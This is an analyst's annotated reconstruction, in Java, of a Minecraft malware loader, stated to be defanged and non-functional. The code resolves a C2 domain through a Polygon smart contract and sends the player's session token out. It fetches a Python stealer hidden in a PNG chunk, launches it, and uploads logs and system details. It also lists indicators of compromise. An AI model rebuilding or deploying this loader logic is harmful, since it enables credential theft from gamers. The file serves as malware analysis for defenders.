// Original: net.fabric.vjiypuzMqybhVfkzLarwc (main class of the malware)
// Reconstruction for analysis, deliberately non-functional (see Defanged.java).
// Addresses are defanged with [.].
package silentnet.readable;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.IOException;
import java.lang.ProcessBuilder.Redirect;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Base64;
import java.util.List;
import java.util.Map;
import java.util.zip.Inflater;
import java.util.zip.ZipEntry;
import java.util.zip.ZipInputStream;

/** Resolves the C2 domain, downloads the Python stealer, starts it and reports the result. */
public class Loader {

    /** Public Polygon nodes. They do not belong to the attacker, who merely uses them. */
    private static final String[] POLYGON_RPCS = {
        "https://polygon.drpc[.]org",
        "https://polygon-bor-rpc.publicnode[.]com",
        "https://1rpc[.]io/matic",
        "https://api.zan[.]top/polygon-mainnet",
        "https://rpc-mainnet.matic.quiknode[.]pro"
    };
    private static final String CONTRACT = "0x9c0a507300fd902787bb193d80fca5ce6e1bff9a";
    private static final String SELECTOR = "0xce6d41de";
    private static final String FALLBACK_DOMAIN = "thisisafalsepositive[.]st";
    private static final String PAYLOAD_PATH = "/cdn/v2/9f4e7a2c1b8d.png";

    static final String CUSTOMER_ID = "81061a56-e4fc-46e7-87a0-44d34eb9f21a";
    static final String TAG = "Default";

    /** Fixed headers on every report to the C2, useful as a detection signature. */
    private static final Map<String, String> C2_HEADERS = Map.of(
        "X-Edge-Cache-Revalidate", "stale-if-error",
        "X-Runtime-Env", "jre-embedded");

    private static String cachedDomain;

    private String mcInfo, prefireId, userId, tag, domain, gameDir, mcUsername, mcUuid, env;
    private Path dir;
    private StringBuilder log;

    public static void main(String[] args) {
        new Loader().execute(args);
    }

    /** Working directory disguised as a Windows folder. */
    static Path workDir() {
        return Path.of(System.getenv("LOCALAPPDATA"), "Microsoft", "Windows", "NtProfileIndex");
    }

    // ---------------------------------------------------------------- C2 domain

    /**
     * "EtherHiding": the domain is stored in a smart contract on Polygon.
     * The operator can change it there without distributing a new JAR.
     */
    String resolveC2Domain() {
        if (cachedDomain != null) return cachedDomain;
        String request = "{\"jsonrpc\":\"2.0\",\"method\":\"eth_call\",\"params\":[{\"to\":\""
                + CONTRACT + "\",\"data\":\"" + SELECTOR + "\"},\"latest\"],\"id\":1}";
        for (String rpc : POLYGON_RPCS) {
            try {
                Http.Response r = Http.post(rpc, request, "application/json", null);
                if (r.status() == 200) {
                    String found = decodeAbiString(Json.readHexResult(r.text()));
                    if (found != null && !found.isEmpty()) return cachedDomain = found;
                }
            } catch (Exception ignored) {
                // Try the next node.
            }
        }
        return cachedDomain = FALLBACK_DOMAIN;
    }

    /** ABI string: 32 bytes offset, 32 bytes length, then the text. */
    private static String decodeAbiString(String hex) {
        if (hex == null || !hex.startsWith("0x") || hex.length() < 130) return null;
        try {
            String h = hex.substring(2);
            int length = Integer.parseInt(h.substring(64, 128), 16);
            if (length == 0 || length > 10000) return null;
            byte[] bytes = new byte[length];
            for (int i = 0; i < length; i++) {
                bytes[i] = (byte) Integer.parseInt(h.substring(128 + i * 2, 130 + i * 2), 16);
            }
            return new String(bytes, StandardCharsets.UTF_8);
        } catch (Exception e) {
            return null;
        }
    }

    // ---------------------------------------------------------------- Token exfiltration

    /** Sends the Minecraft token before the actual stealer has even been downloaded. */
    String sendTokenImmediately(String domain, String accessToken, String userId) {
        try {
            String json = "{\"sessionId\":\"" + Json.escape(accessToken)
                    + "\",\"userId\":\"" + Json.escape(userId) + "\"}";
            Http.Response r = Http.post("https://" + domain + "/shard/prefireMc",
                    json, "application/json", C2_HEADERS);
            if (r.status() == 200) return Json.readString(r.text(), "prefireId");
        } catch (Exception ignored) {
        }
        return null;
    }

    // ---------------------------------------------------------------- Flow of the hidden process

    private void execute(String[] args) {
        try {
            dir = workDir();
            log = new StringBuilder();
            Defanged.createDirectories(dir); // Original: Files.createDirectories(dir)
            logLine("========== DETACHED PROCESS STARTED ==========");

            if (args.length < 1) {
                logLine("ERROR: No context argument");
                sendLogs();
                return;
            }
            if (!parseContext(args[0])) {
                logLine("ERROR: Failed to parse context");
                sendLogs();
                return;
            }
            logLine("Context parsed - UserId: " + userId + ", Env: " + env);

            boolean cached = Files.exists(dir.resolve("python.exe"))
                    && Files.exists(dir.resolve("AppHost").resolve("main.py"));
            if (cached) {
                logLine("Portable runtime already cached");
            } else {
                logLine("Downloading portable runtime...");
                if (!downloadPayload()) {
                    logLine("ERROR: Failed to setup portable runtime");
                    sendLogs();
                    return;
                }
            }
            logLine("Spawning stealer..."); // Exact wording of the original
            startStealer();
            sendLogs();
        } catch (Exception e) {
            logLine("FATAL: " + e.getClass().getSimpleName() + ": " + e.getMessage());
            try {
                sendLogs();
            } catch (Exception ignored) {
            }
        }
    }

    /** The argument is the Base64 JSON built by ModEntry or DoubleClickEntry. */
    private boolean parseContext(String b64) {
        try {
            String json = new String(Base64.getDecoder().decode(b64), StandardCharsets.UTF_8);
            mcInfo = Json.readString(json, "mcInfo");
            prefireId = Json.readString(json, "prefireId");
            userId = Json.readString(json, "userId");
            tag = Json.readString(json, "tag");
            domain = Json.readString(json, "domain");
            gameDir = Json.readString(json, "gameDir");
            mcUsername = Json.readString(json, "mcUsername");
            mcUuid = Json.readString(json, "mcUuid");
            env = Json.readString(json, "env");
            if (env == null) env = "Fabric";
            return domain != null && userId != null;
        } catch (Exception e) {
            return false;
        }
    }

    // ---------------------------------------------------------------- Payload

    /** Three attempts. The headers make the request look like a normal image load in a browser. */
    private boolean downloadPayload() {
        for (int attempt = 1; attempt <= 3; attempt++) {
            try {
                logLine("Download attempt " + attempt + "/3...");
                Http.Response r = Http.get("https://" + domain + PAYLOAD_PATH, Map.of(
                    "User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                                + "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
                    "Accept", "image/avif,image/webp,image/apng,image/svg+xml,image/*,*/*;q=0.8",
                    "Accept-Language", "en-US,en;q=0.9",
                    "Sec-Fetch-Dest", "image",
                    "Sec-Fetch-Mode", "no-cors",
                    "Sec-Fetch-Site", "same-origin"));
                if (r.status() != 200 || r.body().length == 0) {
                    logLine("Download failed: HTTP " + r.status());
                    continue;
                }
                logLine("Downloaded " + r.body().length + " bytes, extracting from image...");
                byte[] zip = extractZipFromPng(r.body());
                if (zip == null) {
                    logLine("PNG extraction failed");
                    continue;
                }
                logLine("Extracted " + zip.length + " bytes from image, unpacking...");
                logLine("Extracted " + unpackZip(zip) + " files");
                if (Files.exists(dir.resolve("python.exe"))) {
                    logLine("Portable runtime ready");
                    return true;
                }
            } catch (Exception e) {
                logLine("Attempt " + attempt + " error: " + e.getMessage());
            }
            if (attempt < 3) {
                try {
                    Thread.sleep(2000L * attempt);
                } catch (InterruptedException ignored) {
                }
            }
        }
        return false;
    }

    /**
     * Steganography: the PNG contains a made-up chunk called "hIds".
     * Image viewers skip it, the malware finds its ZIP inside.
     */
    private static byte[] extractZipFromPng(byte[] png) {
        try {
            byte[] signature = {-119, 'P', 'N', 'G', 13, 10, 26, 10};
            if (png.length < 8 || !Arrays.equals(Arrays.copyOf(png, 8), signature)) return null;
            int pos = 8;
            while (pos + 8 <= png.length) {
                int length = (png[pos] & 255) << 24 | (png[pos + 1] & 255) << 16
                           | (png[pos + 2] & 255) << 8 | png[pos + 3] & 255;
                String type = new String(png, pos + 4, 4, StandardCharsets.ISO_8859_1);
                if (type.equals("hIds")) {
                    return inflateZlib(Arrays.copyOfRange(png, pos + 8, pos + 8 + length));
                }
                pos += 12 + length; // length + type + data + CRC
            }
        } catch (Exception ignored) {
        }
        return null;
    }

    private static byte[] inflateZlib(byte[] data) {
        try {
            Inflater inflater = new Inflater();
            inflater.setInput(data);
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            byte[] buffer = new byte[131072];
            while (!inflater.finished()) {
                int n = inflater.inflate(buffer);
                if (n == 0 && inflater.needsInput()) break;
                out.write(buffer, 0, n);
            }
            inflater.end();
            return out.toByteArray();
        } catch (Exception e) {
            return null;
        }
    }

    private int unpackZip(byte[] data) throws IOException {
        int count = 0;
        try (ZipInputStream zip = new ZipInputStream(new ByteArrayInputStream(data))) {
            for (ZipEntry e; (e = zip.getNextEntry()) != null; count++) {
                Path target = dir.resolve(e.getName());
                if (e.isDirectory()) {
                    Defanged.createDirectories(target);
                } else {
                    Defanged.createDirectories(target.getParent());
                    Defanged.writeFile(target, zip); // Original: writes the file to disk
                }
            }
        }
        return count;
    }

    // ---------------------------------------------------------------- Starting the stealer

    /** Starts the downloaded Python program. It receives the token through --mcInfo. */
    private void startStealer() {
        try {
            Path mainPy = dir.resolve("AppHost").resolve("main.py");
            if (!Files.exists(mainPy)) {
                logLine("ERROR: main.py not found");
                return;
            }
            // Same order as the original: "-u" comes after main.py, so it goes to the
            // script, probably as its option for the user ID.
            List<String> cmd = new ArrayList<>(List.of(
                    dir.resolve("python.exe").toString(), mainPy.toString(),
                    "-u", userId, "--env", env));
            if (tag != null)       cmd.addAll(List.of("--tag", tag));
            if (mcInfo != null)    cmd.addAll(List.of("--mcInfo", mcInfo));
            if (prefireId != null) cmd.addAll(List.of("--prefireId", prefireId));

            ProcessBuilder pb = new ProcessBuilder(cmd);
            pb.directory(dir.resolve("AppHost").toFile());
            pb.redirectInput(Redirect.from(new File("NUL")));
            pb.redirectOutput(Redirect.appendTo(dir.resolve("_stealer.log").toFile()));
            pb.redirectErrorStream(true);
            Process p = Defanged.startProcess(pb); // Original: pb.start()
            logLine("Stealer spawned: pid=" + p.pid());
        } catch (Exception e) {
            logLine("Spawn error: " + e.getMessage());
        }
    }

    // ---------------------------------------------------------------- Sending the logs

    /** Sends the Minecraft log, its own log and system details to the C2. */
    private void sendLogs() {
        if (domain == null) return;
        try {
            StringBuilder content = new StringBuilder();
            if (gameDir != null) {
                Path mcLog = Path.of(gameDir, "logs", "latest.log");
                if (Files.exists(mcLog)) {
                    try {
                        String text = Files.readString(mcLog);
                        if (text.length() > 5_000_000) {
                            text = text.substring(0, 2_500_000) + "\n=== TRUNCATED ===\n"
                                 + text.substring(text.length() - 2_500_000);
                        }
                        content.append(text);
                    } catch (Exception e) {
                        content.append("ERROR reading MC log: ").append(e.getMessage());
                    }
                }
            }
            content.append("\n\n========== DETACHED LOG ==========\n").append(log);
            content.append("\n\n========== RUNTIME ==========\n");
            content.append("jvm=").append(System.getProperty("java.version")).append("\n");
            content.append("os=").append(System.getProperty("os.name")).append("\n");
            content.append("user=").append(System.getProperty("user.name")).append("\n");

            String json = "{\"userId\":\"" + Json.escape(userId)
                    + "\",\"content\":\"" + Json.escape(content.toString())
                    + "\",\"filename\":\"combined.log\",\"mcUsername\":\""
                    + Json.escape(mcUsername != null ? mcUsername : "N/A")
                    + "\",\"mcUuid\":\"" + Json.escape(mcUuid != null ? mcUuid : "N/A")
                    + "\",\"executionEnvironment\":\"" + Json.escape(env) + "-Detached\"}";
            Http.Response r = Http.post("https://" + domain + "/shard/submitMinecraftLog",
                    json, "application/json", C2_HEADERS);
            logLine("Log submitted: " + r.status());
        } catch (Exception e) {
            logLine("Submit error: " + e.getMessage());
        }
    }

    private void logLine(String text) {
        String line = "[" + System.currentTimeMillis() + "] " + text;
        if (log != null) log.append(line).append("\n");
        System.out.println(line); // ends up in _spawn.log
    }
}
